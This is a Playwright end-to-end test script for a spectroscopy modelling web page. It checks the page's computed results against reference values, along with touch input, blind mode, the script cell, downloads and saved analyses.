#!/usr/bin/env node
// Open the page in headless Chromium and check that it shows the reference
// numbers, reacts to the controls, logs no error and requests nothing but its
// own files. Needs Playwright with a Chromium build (not a project dependency);
// with a global install, point Node at it:
//
//   NODE_PATH=$(npm root -g) node tools/check_page.mjs
//
// Serves web/ itself on a free local port. Written for Chromium: another
// browser can be asked for (--browser=webkit, see page_browser.mjs), but
// this whole script has not been tried in one; tools/check_page_core.mjs is
// the part meant for every browser.

import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { readFileSync } from "node:fs";
import { extname, join, normalize } from "node:path";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";
import { execFileSync } from "node:child_process";
import { launchBrowser } from "./page_browser.mjs";
import { ON_DEMAND } from "./stamp_build.mjs";

const root = fileURLToPath(new URL("..", import.meta.url));
const web = join(root, "web");
const types = {
  ".html": "text/html",
  ".js": "text/javascript",
  ".css": "text/css",
  ".json": "application/json",
  ".wasm": "application/wasm",
  ".png": "image/png",
  ".webmanifest": "application/manifest+json",
};
// The page is served at / and, as on GitHub Pages, under /patworks-online/.
// `serverDown` makes every request answer 503, as during an outage.
let serverDown = false;
// The page of an earlier build (before the split card), served from git at
// /old-page/ for the split section's checks: what an old page does with new
// files and stored records. Null when git or that commit is not available.
// (The full hash: CI checks out with full history, and an old-page check that cannot run there fails.)
const OLD_PAGE_COMMIT = "f161d4a98303005757e7670e7b647af7984d2b18";
const oldPageFiles = new Map();
const oldPageFile = (path) => {
  if (!oldPageFiles.has(path)) {
    try {
      oldPageFiles.set(path, execFileSync("git", ["show", `${OLD_PAGE_COMMIT}:web/${path}`], { cwd: fileURLToPath(new URL("..", import.meta.url)), maxBuffer: 1 << 26, stdio: ["ignore", "pipe", "ignore"] }));
    } catch {
      oldPageFiles.set(path, null);
    }
  }
  return oldPageFiles.get(path);
};
// The service-worker checks that need the server to answer differently for
// a file (an old sw.js, an extras module that fails or comes from another
// build) serve the page under a path of their own, here, and change what the
// server answers for it. A Playwright route does not reliably catch a
// service worker's own requests under load: about 1 run in 5 of the upgrade
// check, the old sw.js it was to answer reached this server and the new
// worker was installed from the start. With no route, Playwright does not
// intercept the context's requests at all.
// Each map is file -> { status, type, body }.
const swPaths = new Map([
  ["/sw-mixed/", new Map()],
  ["/sw-upgrade/", new Map()],
]);
const largeAsked = []; // what is asked for of web/data/on-demand/, by whom ever: the page, a worker, the offline copy
const server = createServer(async (request, response) => {
  if (request.url.includes(`/${ON_DEMAND}`)) largeAsked.push(request.url);
  if (serverDown) return response.writeHead(503).end("Service unavailable");
  let path = normalize(decodeURIComponent(new URL(request.url, "http://x").pathname));
  if (path.startsWith("/old-page/")) {
    const body = oldPageFile(path === "/old-page/" ? "index.html" : path.slice("/old-page/".length));
    return body ? response.writeHead(200, { "content-type": types[extname(path)] ?? types[".html"] }).end(body) : response.writeHead(404).end();
  }
  const swPath = [...swPaths.keys()].find((prefix) => path.startsWith(prefix));
  if (swPath) {
    const file = path.slice(swPath.length);
    const answer = swPaths.get(swPath).get(file);
    if (answer) return response.writeHead(answer.status, { "content-type": answer.type ?? "text/plain" }).end(answer.body ?? "");
    path = `/${file}`;
  } else if (path.startsWith("/patworks-online/")) path = path.slice("/patworks-online".length);
  else if (path === "/patworks-online") path = "/";
  try {
    const body = await readFile(join(web, path === "/" ? "index.html" : path));
    response.writeHead(200, { "content-type": types[extname(path)] ?? types[".html"] }).end(body);
  } catch {
    response.writeHead(404).end();
  }
});
await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const origin = `http://127.0.0.1:${server.address().port}`;

const reference = JSON.parse(readFileSync(join(root, "crates/patworks-core/tests/fixtures/beer_reference.json"), "utf8"));
const expected = (name) => {
  const entry = reference.cases.find((c) => c.name === name);
  const best = entry.cv[0].bestNumComponents;
  return { lv: String(best), rmsecv: entry.cv[0].rmsecv[best - 1].toFixed(3), rmsep: entry.pls.rmsep[best - 1].toFixed(3) };
};

let failures = 0;
const check = (what, actual, wanted) => {
  const ok = JSON.stringify(actual) === JSON.stringify(wanted);
  if (!ok) failures++;
  console.log(`${ok ? "ok  " : "FAIL"} ${what}: ${JSON.stringify(actual)}${ok ? "" : ` (expected ${JSON.stringify(wanted)})`}`);
};

/**
 * Where a sample is drawn, for a tap. The chart is in view and has stood still
 * for two frames (cards above it can still grow after the numbers appear), and
 * no other sample is drawn within `apart` pixels: a tap selects the nearest
 * one, so with two samples on top of each other a third of a pixel decides.
 * T1 and C1, and C12 and C13, are such pairs in the residual plot and in
 * predicted vs measured. In the spectra all samples lie close together;
 * `apart` is 0 there.
 */
const targetOf = async (target, chart, set, index, apart = 4) => {
  await target.locator(`#chart-${chart}`).scrollIntoViewIfNeeded();
  const found = await target.evaluate(async ([c, s, i, apart]) => {
    const page = globalThis.patworksPage;
    const frame = () => new Promise((done) => requestAnimationFrame(done));
    let at = page.point(c, s, i);
    for (let still = 0, tries = 0; still < 2 && tries < 300; tries++) {
      await frame();
      const next = page.point(c, s, i);
      still = Math.hypot(next.x - at.x, next.y - at.y) < 0.01 ? still + 1 : 0;
      at = next;
    }
    const numbers = page.numbers();
    let rival = null;
    if (apart > 0) {
      for (const [other, count] of [["cal", numbers.ids.length - numbers.testPredictions.length], ["test", numbers.testPredictions.length]]) {
        for (let k = 0; k < count; k++) {
          if (other === s && k === i) continue;
          const q = page.point(c, other, k);
          const distance = Math.hypot(q.x - at.x, q.y - at.y);
          if (distance < apart && !(distance >= rival?.distance)) rival = { set: other, index: k, distance };
        }
      }
    }
    return { x: at.x, y: at.y, rival };
  }, [chart, set, index, apart]);
  if (found.rival) throw new Error(`check_page: ${set} ${index} is drawn ${found.rival.distance.toFixed(2)} px from ${found.rival.set} ${found.rival.index} in ${chart}: a tap there can select either; choose a sample that stands alone`);
  return found;
};

const browser = await launchBrowser();
const page = await browser.newPage({ viewport: { width: 1280, height: 900 } });

// The page computes in a worker, so a result arrives a little after the
// action that asked for it. After every action, wait until the page is idle
// (it flags itself with data-busy while a computation is outstanding).
let idleTimeouts = 0;
const idle = (target) =>
  target.waitForFunction(() => !document.body?.dataset.busy, null, { timeout: 30000 }).catch((error) => {
    // A closed page or a navigation is fine; a page that stays busy is a failure.
    if (/Timeout/.test(String(error))) idleTimeouts++;
  });
/** The page has read its build and redrawn for it (the last redraw of a start). */
const buildShown = (target) => target.waitForFunction(() => / · build \S/.test(document.getElementById("engine").textContent), null, { timeout: 30000 });
/** What a page holds of its blind mode, in its state and its stored record, for a failure's report. */
const blindReport = (target) =>
  target.evaluate(() => {
    const page = globalThis.patworksPage;
    const { blind, revealed, audit, exposures, curationLog } = page.state();
    return JSON.stringify({ blind, revealed, audit, exposures, curationLog, model: Boolean(page.numbers()), busy: document.body.dataset.busy ?? null, engine: page.engine(), tapped: globalThis.tapped, stored: Object.fromEntries(Object.entries(localStorage).filter(([key]) => /:logs:v4$|:shown|notes/.test(key))) });
  });
/**
 * Tap Lock and show test results, and wait until they are shown. A tap whose
 * click lands beside the button (the page moved between the touch and its
 * click) is a fault of the page: it fails here, with where the button was and
 * what got the click, and the button is then pressed by code so that the rest
 * still says something.
 */
const lockByTap = async (target) => {
  await target.evaluate(() => {
    const top = () => Math.round(document.getElementById("reveal").getBoundingClientRect().y + scrollY);
    globalThis.tapped = [`button at ${top()}`];
    for (const type of ["touchstart", "touchend", "click"]) addEventListener(type, (event) => globalThis.tapped.push(`${type} on ${event.target.id || event.target.tagName}, button at ${top()}`), { capture: true, once: true });
  });
  await target.locator("#reveal").tap();
  const shown = await target.waitForFunction(() => globalThis.patworksPage.state().revealed, null, { timeout: 5000 }).then(() => true, () => false);
  if (shown) return;
  check("a tap on Lock and show test results locks", await blindReport(target), "locked");
  await target.evaluate(() => document.getElementById("reveal").click());
};
/** A study with batches in the design of the page before it kept them whole: 5 venetian blinds by row, every row equal, for a typed reason. */
const byRow = async (target) => {
  await target.uncheck("#batch-whole");
  await target.selectOption("#batch-unit", "row");
  await target.selectOption("#cv-method", "venetian");
  await target.fill("#cv-folds", "5");
  await target.press("#cv-folds", "Enter");
  await idle(target);
  await target.fill("#batch-reason", "to compare with the design by row");
  await target.click("#batch-anyway");
  await idle(target);
};
const settleAfter = (proto, names, pageOf) => {
  for (const name of names) {
    const original = proto[name];
    proto[name] = async function (...args) {
      const value = await original.apply(this, args);
      await idle(pageOf(this));
      return value;
    };
  }
};
const actions = ["click", "tap", "check", "uncheck", "fill", "press", "selectOption", "setInputFiles", "dispatchEvent"];
settleAfter(Object.getPrototypeOf(page.locator("body")), actions, (locator) => locator.page());
settleAfter(Object.getPrototypeOf(page), ["click", "selectOption", "setInputFiles", "reload"], (p) => p);
settleAfter(Object.getPrototypeOf(page.mouse), ["up"], function (mouse) {
  return mouse._page ?? page;
});
settleAfter(Object.getPrototypeOf(page.touchscreen), ["tap"], function (touchscreen) {
  return touchscreen._page ?? page;
});
const errors = [];
const foreign = [];
page.on("console", (message) => message.type() === "error" && errors.push(message.text()));
page.on("pageerror", (error) => errors.push(error.message));
page.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));

await page.goto(origin);
await page.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
const tiles = () =>
  page.evaluate(() => ({
    lv: document.getElementById("tile-lv").textContent,
    rmsecv: document.getElementById("tile-rmsecv").textContent,
    rmsep: document.getElementById("tile-rmsep").textContent,
  }));

check("SNV, 400-2250 nm, venetian blinds", await tiles(), expected("SNV, 400-2250 nm"));
await page.click('button.preset[data-from="1100"]');
check("SNV, 1100-1328 nm, venetian blinds", await tiles(), expected("SNV, 1100-1328 nm"));
await page.selectOption("#pre-scatter", "none");
await page.click('button.preset[data-from="400"][data-to="2250"]');
check("raw, 400-2250 nm, venetian blinds", await tiles(), expected("raw, 400-2250 nm"));

// Scatter correction and derivatives, each against the independent
// reference (tools/make_beer_reference.py fits MSC inside every fold).
// (The Preprocessing card's selects replace the radio buttons of the first page.)
await page.selectOption("#pre-scatter", "msc");
check("MSC, 400-2250 nm, venetian blinds (MSC refitted per fold)", await tiles(), expected("MSC, 400-2250 nm"));
await page.selectOption("#pre-scatter", "snv");
await page.selectOption("#pre-filter", "sg1");
check("SNV + 1st derivative (SG 15, order 2), 400-2250 nm", await tiles(), expected("SNV, 1st derivative (SG 15, order 2), 400-2250 nm"));
check("the window field is enabled with a derivative", await page.isEnabled("#sg-window"), true);
await page.selectOption("#pre-scatter", "none");
await page.selectOption("#pre-filter", "none");
check("no derivative: the window field is disabled", await page.isEnabled("#sg-window"), false);
// A link names the chain; the generated code reproduces it.
await page.goto(`${origin}/?pre=${encodeURIComponent("msc>sg(21,2,2)")}&from=1100&to=1600`);
await page.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
check("a link opens MSC + 2nd derivative (SG 21), 1100-1600 nm", await tiles(), expected("MSC, 2nd derivative (SG 21, order 2), 1100-1600 nm"));
check(
  "its controls show MSC, 2nd derivative, window 21",
  await page.evaluate(() => ["pre-scatter", "pre-filter", "sg-window"].map((id) => document.getElementById(id).value)),
  ["msc", "sg2", "21"],
);
await page.locator("#code-panel summary").click();
check("the code names the steps", /pw\.msc\(\), pw\.savgol\(\{ window: 21, polyOrder: 2, derivative: 2 \}\)/.test(await page.textContent("#code")), true);
await page.click("#code-run");
await page.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
check("Run it here reproduces MSC + derivative through patworks.js", /^Same results/.test(await page.textContent("#code-status")), true);
await page.locator("#code-panel summary").click();
await page.goto(`${origin}/?pre=${encodeURIComponent("msc>sg(14,2,1)")}`);
await page.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
check("an invalid chain in a link (even SG window) is ignored", await page.evaluate(() => globalThis.patworksPage.state().preprocess) !== "msc>sg(14,2,1)", true);
for (const bad of ["constructor", "__proto__", "toString>sg(15,2,1)", "sg(15,5,2)"]) {
  await page.goto(`${origin}/?pre=${encodeURIComponent(bad)}`);
  await page.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–", null, { timeout: 15000 }).catch(() => {});
  check(`a link with ?pre=${bad} is ignored and the page starts`, (await page.evaluate(() => globalThis.patworksPage?.state().preprocess)) !== bad && (await page.textContent("#tile-rmsecv")) !== "–", true);
}
// The SG window field shows the window the model uses.
await page.goto(`${origin}/?pre=${encodeURIComponent("msc>sg(21,2,2)")}`);
await page.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
for (const [typed, used] of [["4", "5"], ["14", "15"], ["60", "51"], ["", "51"]]) {
  await page.fill("#sg-window", typed);
  await page.press("#sg-window", "Enter");
  await page.click("h1");
  check(`SG window typed "${typed}" (empty keeps the last): the field and the model use ${used}`, [await page.inputValue("#sg-window"), (await page.evaluate(() => globalThis.patworksPage.state().preprocess))], [used, `msc>sg(${used},2,2)`]);
}
await page.goto(`${origin}/?pre=none`);
await page.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");

// Drag across the spectra: the window inputs follow and the model is refitted.
// The chart is scrolled into view first: how far down it sits depends on the
// fonts (CI's wrap the controls above it onto more lines than this container's).
await page.locator("#chart-spectra").scrollIntoViewIfNeeded();
const spectra = await page.locator("#chart-spectra").boundingBox();
await page.mouse.move(spectra.x + spectra.width * 0.3, spectra.y + 100);
await page.mouse.down();
await page.mouse.move(spectra.x + spectra.width * 0.5, spectra.y + 120, { steps: 5 });
await page.mouse.up();
const from = Number(await page.inputValue("#window-from"));
const to = Number(await page.inputValue("#window-to"));
check("dragging selects a window inside 400-2250 nm", from > 400 && to < 2250 && to > from, true);

// Hovering a spectrum names the beer (in view whatever the height of the controls above it).
await page.locator("#chart-spectra").scrollIntoViewIfNeeded();
const spectraInView = await page.locator("#chart-spectra").boundingBox();
await page.mouse.move(spectraInView.x + spectraInView.width * 0.45, spectraInView.y + spectraInView.height * 0.5);
const tip = await page.evaluate(() => (document.getElementById("tooltip").hidden ? "" : document.getElementById("tooltip").textContent));
check("hovering a spectrum shows its beer and extract", /beer [CT]\d+.*% Plato/.test(tip), true);

// ------------------------------------------------------------------
// The first iPad calculation (handoff Appendix A2), with touch input on an
// emulated iPad: SNV, full range, 4 LV fixed, five venetian blinds.
const { devices } = createRequire(import.meta.url)("playwright");
const tablet = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const ipad = await tablet.newPage();
ipad.on("console", (message) => message.type() === "error" && errors.push(`iPad: ${message.text()}`));
ipad.on("pageerror", (error) => errors.push(`iPad: ${error.message}`));
ipad.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
const opened = Date.now();
await ipad.goto(origin);
await ipad.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
console.log(`     (iPad emulation: first result ${Date.now() - opened} ms after navigation; ${await ipad.textContent("#engine")})`);
// The first fit runs on the page while the worker starts; later fits run in it.
await ipad.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
await ipad.selectOption("#lv", "3");
check(
  "iPad: once started, the worker computes what is shown",
  [(await ipad.evaluate(() => globalThis.patworksPage.engine())).where, /in a worker/.test(await ipad.textContent("#engine"))],
  ["worker", true],
);
// A burst of changes without waiting: the worker computes the first and the
// last only, and only the last is drawn.
const before = await ipad.evaluate(() => globalThis.patworksPage.engine());
await ipad.evaluate(() => {
  const select = document.getElementById("lv");
  for (const value of ["1", "2", "9", "5", "8", "6"]) {
    select.value = value;
    select.dispatchEvent(new Event("change"));
  }
});
await idle(ipad);
const after = await ipad.evaluate(() => globalThis.patworksPage.engine());
check(
  "iPad: a burst of six changes is computed twice and drawn once, ending on the last",
  [after.posted - before.posted, after.drawn - before.drawn, await ipad.textContent("#tile-lv"), await ipad.inputValue("#lv")],
  [2, 1, "6", "6"],
);
check(
  "iPad: afterwards nothing is left busy or dimmed",
  await ipad.evaluate(() => [Boolean(document.body.dataset.busy), document.getElementById("app").classList.contains("stale")]),
  [false, false],
);
await ipad.selectOption("#lv", "4");
check(
  "iPad: SNV, full range, 4 LV: RMSECV, RMSEP, R², bias",
  await ipad.evaluate(() => ["tile-rmsecv", "tile-rmsep", "tile-r2", "tile-bias"].map((id) => document.getElementById(id).textContent)),
  ["1.186", "0.792", "0.895", "bias +0.004 % Plato"],
);
check("iPad: the error ranking starts with T2 and T1", await ipad.$$eval("#share-list .id", (ids) => ids.slice(0, 2).map((e) => e.textContent)), ["T2", "T1"]);
check("iPad: T1 and T2 carry 70.3 % of the squared test error", /T2 and T1 carry 70\.3 %/.test(await ipad.textContent("#share-hint")), true);

await ipad.locator("#share-list button").first().tap();
check("iPad: tapping T2 in the ranking selects it", /Test beer T2.*36\.0 % of the squared test error/.test(await ipad.textContent("#selection-text")), true);
check("iPad: the selected beer is marked in the ranking", await ipad.getAttribute("#share-list button >> nth=0", "aria-pressed"), "true");

const tapAt = async (chart, set, index) => {
  const point = await targetOf(ipad, chart, set, index, chart === "spectra" ? 0 : 4);
  await ipad.touchscreen.tap(point.x, point.y);
  return ipad.evaluate(() => globalThis.patworksPage.state().selected);
};
check("iPad: tapping T20 in the residual plot selects it", await tapAt("residuals", "test", 19), { set: "test", index: 19 });
check("iPad: the selection names T20's source row", /Test beer T20 \(test source row 20\)/.test(await ipad.textContent("#selection-text")), true);
check("iPad: tapping T20 again clears the selection", await tapAt("residuals", "test", 19), null);
check("iPad: tapping calibration beer C7 in predicted vs measured", await tapAt("predicted", "cal", 6), { set: "cal", index: 6 });
check("iPad: tapping a spectrum selects that beer", await tapAt("spectra", "test", 4), { set: "test", index: 4 });
check("iPad: tapping a PCA score selects that beer", await tapAt("scores", "test", 2), { set: "test", index: 2 });
// The outlier panel: tapping the calibration beer with the largest T² selects it.
const farthest = await ipad.evaluate(() => {
  const o = globalThis.patworksPage.outliers();
  return Array.from(o.t2).indexOf(Math.max(...o.t2));
});
check("iPad: tapping the largest T² in the outlier panel selects that beer", await tapAt("outliers", "cal", farthest), { set: "cal", index: farthest });
check(
  "iPad: the outlier hint names the samples beyond a limit and the chance rate",
  /dashed lines are 95 % limits.*about 1 in 20 is expected/.test(await ipad.textContent("#outliers-hint")),
  true,
);
await ipad.locator("#selection-clear").tap();
check("iPad: Clear selection", await ipad.evaluate(() => globalThis.patworksPage.state().selected), null);

// Reproduce from code: the button makes the same API calls; then run the
// generated text itself and compare with the A2 reference.
await ipad.locator("#code-panel summary").tap();
await ipad.locator("#code-run").tap();
await ipad.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
const status = await ipad.textContent("#code-status");
check("iPad: Run it here reproduces the plots through patworks.js", /^Same results: 40 cross-validation and 20 test predictions/.test(status), true);
const code = await ipad.textContent("#code");
const run = await ipad.evaluate(async (text) => {
  const AsyncFunction = (async () => {}).constructor;
  const body = text.replace(/\n\(\{ cv, evaluation \}\);$/, "\nreturn { cv, evaluation };");
  const { cv, evaluation } = await new AsyncFunction(body)();
  return { rmsecv: cv.rmse, rmsep: evaluation.rmse, bias: evaluation.bias, r2: evaluation.r2, first: evaluation.rows.slice(0, 2).map((r) => r.predicted) };
}, code);
const a2 = [1.186414282, 0.792166593, 0.0042708778, 0.894648622, 6.3140472843, 9.2669280787];
const worst = Math.max(...[run.rmsecv, run.rmsep, run.bias, run.r2, ...run.first].map((v, i) => Math.abs(v - a2[i])));
check("iPad: the generated code, executed, matches Appendix A2 within 1e-9", worst < 1e-9, true);
const refused = await ipad.evaluate(async () => {
  const pw = await import("./patworks.js");
  const beer = await pw.datasets.load("beer");
  const fitted = await pw.pipeline(pw.snv(), pw.pls({ components: 4 })).fit(beer.window(1100, 1328).role("calibration"));
  try {
    await fitted.predict(beer.role("test"));
    return "accepted";
  } catch (error) {
    return error.code;
  } finally {
    fitted.dispose();
  }
});
check("iPad: a model refuses spectra on another wavelength axis", refused, "AXIS_MISMATCH");
// A link opens the first calculation directly, and the numbers download.
await ipad.goto(`${origin}/?lv=4&pre=snv&from=400&to=2250`);
await ipad.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
check("iPad: ?lv=4 opens the 4-LV calculation", await ipad.textContent("#tile-rmsep"), "0.792");
await ipad.locator("summary", { hasText: "test set predictions" }).tap();
const [download] = await Promise.all([ipad.waitForEvent("download"), ipad.locator("#download-csv").tap()]);
const csv = (await readFile(await download.path(), "utf8")).trim().split("\n");
const t2 = csv.find((line) => line.startsWith("T2,")).split(",");
check("iPad: the CSV starts with its header, then 40 + 20 beers; T2's share", [csv.length, csv[0].split(",").length, csv[0].split(",")[0], Number(t2[8]).toFixed(4)], [61, 17, "id", "0.3604"]);
check(
  "iPad: the CSV header starts with beer's nine columns as always",
  csv[0].split(",").slice(0, 9).join(","),
  "id,role,source_row,fold,measured_pct_plato,predicted_pct_plato,prediction,residual_pct_plato,share_of_test_sse",
);
check("iPad: the CSV file name carries the settings", download.suggestedFilename().startsWith("patworks-beer-snv-4lv-400-2250nm-venetian5"), true);

// Selecting a test beer while the test set is hidden shows the test set again.
await ipad.locator("#show-test").uncheck();
await ipad.locator("#share-list button").first().tap();
check(
  "iPad: selecting T2 with the test set hidden shows it again",
  await ipad.evaluate(() => [globalThis.patworksPage.state().showTest, document.getElementById("show-test").checked]),
  [true, true],
);

// Empty values in the address are ignored rather than read as 0.
await ipad.goto(`${origin}/?lv=4&from=&to=`);
await ipad.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
check("iPad: ?from=&to= keeps the full window", [await ipad.inputValue("#window-from"), await ipad.inputValue("#window-to")], ["400", "2250"]);
await tablet.close();

// Blind mode: test outcomes stay hidden until the model is locked, and every
// model whose test results are then seen is logged, across reloads.
const blindContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const blind = await blindContext.newPage();
blind.on("console", (message) => message.type() === "error" && errors.push(`blind: ${message.text()}`));
blind.on("pageerror", (error) => errors.push(`blind: ${error.message}`));
await blind.goto(`${origin}/?blind=1&lv=4`);
await blind.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
const shown = () =>
  blind.evaluate(() => ({
    rmsecv: document.getElementById("tile-rmsecv").textContent,
    rmsep: document.getElementById("tile-rmsep").textContent,
    r2: document.getElementById("tile-r2").textContent,
    ranking: document.querySelectorAll("#share-list button").length,
    measuredT1: document.querySelector("#table-test tbody tr td:nth-child(2)").textContent,
  }));
check("blind: RMSECV shown, test outcomes hidden", await shown(), { rmsecv: "1.186", rmsep: "hidden", r2: "hidden", ranking: 0, measuredT1: "hidden" });
const blindBody = await blind.textContent("body");
check("blind: no test outcome (RMSEP 0.792, T2's 36.0 %) anywhere in the page text", /0\.792|36\.0 %/.test(blindBody), false);
const tapBlind = async (chart, set, index) => {
  const point = await targetOf(blind, chart, set, index);
  await blind.touchscreen.tap(point.x, point.y);
  return blind.evaluate(() => globalThis.patworksPage.state().selected?.set ?? null);
};
check("blind: tapping where T2's residual would be does not select a test beer", (await tapBlind("residuals", "test", 1)) === "test", false);
await lockByTap(blind);
check("blind: Lock and show test results reveals RMSEP", await blind.textContent("#tile-rmsep"), "0.792");
check("blind: the lock is logged with its model", /SNV, 400–2250 nm, 4 LV, venetian blinds \(5 folds\): locked/.test(await blind.textContent("#blind-status")), true);
await blind.selectOption("#lv", "7");
check("blind: a model seen after locking is logged too", /7 LV, venetian blinds \(5 folds\): seen after locking/.test(await blind.textContent("#blind-status")), true);
await blind.locator("#reblind").tap();
check("blind: Blind again hides the outcomes and keeps the log", [await blind.textContent("#tile-rmsep"), (await blind.$$("#blind-status li")).length], ["hidden", 2]);
await blind.reload();
await blind.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
check("blind: the log survives a reload", (await blind.$$("#blind-status li")).length, 2);
await blind.fill("#script", 'print("hello")');
await blind.locator("#script-run").tap();
await blind.waitForFunction(() => /^Done/.test(document.getElementById("script-status").textContent));
check("blind: running a script while blind is logged", /script run while blind/.test(await blind.textContent("#blind-status")), true);
await blind.locator("summary", { hasText: "test set predictions" }).tap();
const [blindDownload] = await Promise.all([blind.waitForEvent("download"), blind.locator("#download-csv").tap()]);
const blindCsv = (await readFile(await blindDownload.path(), "utf8")).trim().split("\n");
const blindT2 = blindCsv.find((line) => line.startsWith("T2,")).split(",");
check("blind: the CSV leaves test references, residuals and shares empty", [blindT2[4], blindT2[7], blindT2[8], blindDownload.suggestedFilename().includes("-blind")], ["", "", "", true]);
await blindContext.close();

// The script cell: the generated script runs in a worker and matches the
// page; helpers print, tabulate, plot and select; errors give the line; Stop
// ends an endless loop while the page keeps working; Save and Open restore
// the analysis in a fresh browser and compare every prediction.
const scriptContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const cell = await scriptContext.newPage();
cell.on("console", (message) => message.type() === "error" && errors.push(`script: ${message.text()}`));
cell.on("pageerror", (error) => errors.push(`script: ${error.message}`));
cell.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
await cell.goto(`${origin}/?lv=4`);
await cell.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
const runCell = async (code) => {
  if (code !== undefined) await cell.fill("#script", code);
  await cell.locator("#script-run").tap();
  await cell.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 20000 });
  return cell.textContent("#script-status");
};
check("script: the cell starts with the settings as code", (await cell.inputValue("#script")).includes("pw.pls({ components: 4, scale: false })"), true);
check("script: the generated script runs in the worker", /^Done in/.test(await runCell()), true);
const printed = JSON.parse(await cell.locator("#script-output pre").first().textContent());
check(
  "script: its RMSECV and RMSEP match Appendix A2",
  Math.max(Math.abs(printed.rmsecv - 1.186414282), Math.abs(printed.rmsep - 0.792166593)) < 1e-9,
  true,
);
check("script: console.table shows the 20 test rows", await cell.locator("#script-output table tbody tr").count(), 20);
await runCell(
  'const pw = await import("./patworks.js");\nawait pw.load();\nconst test = (await pw.datasets.load("beer")).role("test");\n' +
    'plot.scatter({ x: Array.from(test.y), y: Array.from(test.y), labels: test.ids });\nplot.line({ x: [1, 2, 3], ys: [[1, 2, 3], [3, 2, 1]], names: ["a", "b"] });\n' +
    'select("T2");\nprint(1 / 3);\nthrow new Error("boom");',
);
check(
  "script: plots, select, print at full precision, error with its line",
  [
    await cell.locator("#script-output canvas").count(),
    await cell.evaluate(() => JSON.stringify(globalThis.patworksPage.state().selected)),
    await cell.locator("#script-output pre").first().textContent(),
    await cell.locator("#script-output pre.error").textContent(),
  ],
  [2, '{"set":"test","index":1}', "0.3333333333333333", "Error: boom (line 8)"],
);
await cell.fill("#script", "while (true) {}");
await cell.locator("#script-run").tap();
await cell.waitForTimeout(500);
await cell.selectOption("#lv", "5");
check("script: the page keeps working during an endless script", await cell.textContent("#tile-lv"), "5");
await cell.locator("#script-stop").tap();
check("script: Stop ends it", /^Stopped after/.test(await cell.textContent("#script-status")), true);
await cell.fill("#script", "for (let i = 0; ; i++) print('step ' + i);");
await cell.locator("#script-run").tap();
await cell.waitForTimeout(800);
await cell.selectOption("#lv", "6");
check("script: an endless print loop leaves the page working", await cell.textContent("#tile-lv"), "6");
await cell.locator("#script-stop").tap();
check(
  "script: …and its output is capped at 200 lines plus a notice",
  [await cell.locator("#script-output pre").count(), /^Stopped after/.test(await cell.textContent("#script-status"))],
  [201, true],
);
await cell.fill("#script", "print({ r2: NaN, fit: [1, Infinity], when: new Date(0) });\nthrow Symbol('odd');");
check("script: a thrown Symbol still ends the run", /^Stopped with an error/.test(await runCell()), true);
check(
  "script: NaN, Infinity and dates print as themselves",
  /"r2": "NaN"[\s\S]*"Infinity"[\s\S]*"1970-01-01T00:00:00.000Z"/.test(await cell.locator("#script-output pre").first().textContent()),
  true,
);
// Attach a CSV (beer, as Example CSV writes it) and analyse it from the script.
const [example] = await Promise.all([cell.waitForEvent("download"), cell.locator("#script-example").tap()]);
await cell.setInputFiles("#script-files-input", await example.path());
await cell.waitForFunction(() => /Attached, as files/.test(document.getElementById("script-files").textContent));
check("script: an attached file is listed", /Attached, as files\["…"\]: /.test(await cell.textContent("#script-files")), true);
const attachedName = (await cell.textContent("#script-files")).match(/: (.+?) \(/)[1];
check(
  "script: a script fits the attached CSV and gets Appendix A2's RMSEP",
  await runCell(
    `const pw = await import("./patworks.js");\nawait pw.load();\nconst data = pw.datasets.fromCSV(files[${JSON.stringify(attachedName)}]);\n` +
      `const fitted = await pw.pipeline(pw.snv(), pw.pls({ components: 4 })).fit(data.role("calibration"));\n` +
      `const e = await pw.evaluate(data.role("test"), await fitted.predict(data.role("test")));\nprint(e.rmse);`,
  ).then(async (status) => [/^Done/.test(status), Math.abs(Number(await cell.locator("#script-output pre").first().textContent()) - 0.792166593) < 1e-9]),
  [true, true],
);
await runCell('files["not-attached.csv"]');
check(
  "script: asking for a file that is not attached names the ones that are",
  /No attached file is called "not-attached\.csv"\. Attached: "/.test(await cell.locator("#script-output pre.error").textContent()),
  true,
);
await cell.fill("#script", 'print("saved script")');
// Save something far from the defaults: no preprocessing, a window, shuffled k-fold with a seed.
await cell.selectOption("#pre-scatter", "none");
await cell.locator('button.preset[data-from="1100"]').tap();
await cell.selectOption("#cv-method", "kfold");
await cell.fill("#cv-seed", "123");
await cell.locator("#cv-seed").press("Enter");
await cell.locator("#cv-seed").dispatchEvent("change");
await cell.selectOption("#lv", "5");
const [saved] = await Promise.all([cell.waitForEvent("download"), cell.locator("#analysis-save").tap()]);
const savedJson = JSON.parse(await readFile(await saved.path(), "utf8"));
check(
  "save: the file holds settings, script and every prediction",
  [savedJson.schema, savedJson.settings.numComponents, savedJson.settings.cvMethod, savedJson.settings.seed, savedJson.script, savedJson.results.testPredictions.length, savedJson.results.outOfFoldPredictions.length],
  ["patworks.analysis", 5, "kfold", 123, 'print("saved script")', 20, 40],
);
const reopenContext = await browser.newContext({ ...devices["iPad (gen 7)"] });
const reopened = await reopenContext.newPage();
